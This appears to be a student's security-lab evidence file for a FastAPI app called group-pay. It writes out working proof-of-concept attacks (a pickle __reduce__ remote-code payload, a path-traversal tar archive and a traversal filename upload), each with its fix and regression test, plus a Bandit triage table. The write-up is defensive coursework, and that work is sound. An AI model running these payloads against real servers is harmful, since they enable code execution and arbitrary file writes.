# Lab 7 - Dangerous conveniences: evidence (Task 7)

## Setup

Old code in its own folder, one server per terminal:

```bash
# after Task 6, for attacks 1 and 3
mkdir -p /tmp/grouppay-old
git -C ~/git/group-pay archive 4fbf9f7 | tar -x -C /tmp/grouppay-old
cd /tmp/grouppay-old
~/git/group-pay/.venv/bin/uvicorn app.main:app --port 8007
```

```bash
# starter, for attack 2 (Task 5 already blocks .tar files)
mkdir -p /tmp/grouppay-starter
git -C ~/git/group-pay archive 7289221 | tar -x -C /tmp/grouppay-starter
cd /tmp/grouppay-starter
~/git/group-pay/.venv/bin/uvicorn app.main:app --port 8008
```

The attacks run from `/tmp`.

## Attack 1 - Pickle runs code

`pickle.loads` calls the function that `__reduce__` returns:

```bash
cat > make_evil.py <<'EOF'
import pickle

class RCE:
    def __reduce__(self):
        return (eval, ("__import__('os').system('echo HACKED > /tmp/grouppay-lab7-proof') or {'expenses': []}",))

open("evil.pkl", "wb").write(pickle.dumps(RCE()))
EOF
python3 make_evil.py

curl -X POST localhost:8007/api/reports/import -H 'Content-Type: application/octet-stream' --data-binary @evil.pkl
{"imported_rows":0}

cat /tmp/grouppay-lab7-proof
HACKED
```

**Result:** 200, and the server ran our code. No login was needed.

**Fix:** the import only accepts JSON up to 1 MB and checks it against `ReportIn`. The same request now gets 422 and writes no file.

**Test:** `test_pickle_rejected` in [test_dangerous_inputs.py](../tests/test_dangerous_inputs.py)

## Attack 2 - Tar writes outside `uploads/`

Works with Python 3.13 and with the versions from the task sheet (Python 3.9.6, FastAPI 0.128.8, uvicorn 0.39.0).

```bash
echo HACKED > innocent.txt
tar -cPf evil.tar --transform='s|innocent.txt|../../../../../../../../tmp/grouppay-tar-proof|' innocent.txt
tar -tPf evil.tar
../../../../../../../../tmp/grouppay-tar-proof

curl -X POST localhost:8008/api/groups/1/receipt -F "file=@evil.tar;filename=receipt.tar"
{"stored":"uploads/receipt.tar"}

cat /tmp/grouppay-tar-proof
HACKED
```

**Result:** 200, and `extractall` followed the `../` in the member name.

**Policy:** archives are rejected.

**Fix:** only PNG and JPEG files are accepted (due to Task 5), and the unpacking code is removed.

**Test:** `test_tar_rejected` in [test_dangerous_inputs.py](../tests/test_dangerous_inputs.py)

## Attack 3 - Filename writes outside `uploads/`

Since Task 5 the file needs a PNG or JPEG name and signature, so `evil.png` is a PNG signature followed by `HACKED`.

```bash
printf '\x89PNG\r\n\x1a\nHACKED\n' > evil.png
curl -X POST localhost:8007/api/groups/1/receipt -F "file=@evil.png;filename=../../../../../../../../tmp/grouppay-traversal-proof.png"
{"stored":"uploads/../../../../../../../../tmp/grouppay-traversal-proof.png"}

tail -n 1 /tmp/grouppay-traversal-proof.png
HACKED
```

**Result:** 200, and the file landed in `/tmp` instead of `uploads/`.

**Fix:** the server creates a random name and picks `.png` or `.jpg` from the file signature. The same request still gets 200, but the file stays in `uploads/`.

**Test:** `test_filename_traversal_ignored` in [test_dangerous_inputs.py](../tests/test_dangerous_inputs.py)

## Bandit report

`bandit -r app/`

| Finding | Severity | Triage |
|---|---|---|
| MD5 for passwords | High | Real, open |
| Request without timeout | Medium | Real, open |
| `DB_PASSWORD` in code | Low | Real, open |
| `JWT_SECRET` in code | Low | Real, open |
| `AWS_SECRET_ACCESS_KEY` in code | Low | Example value, open |
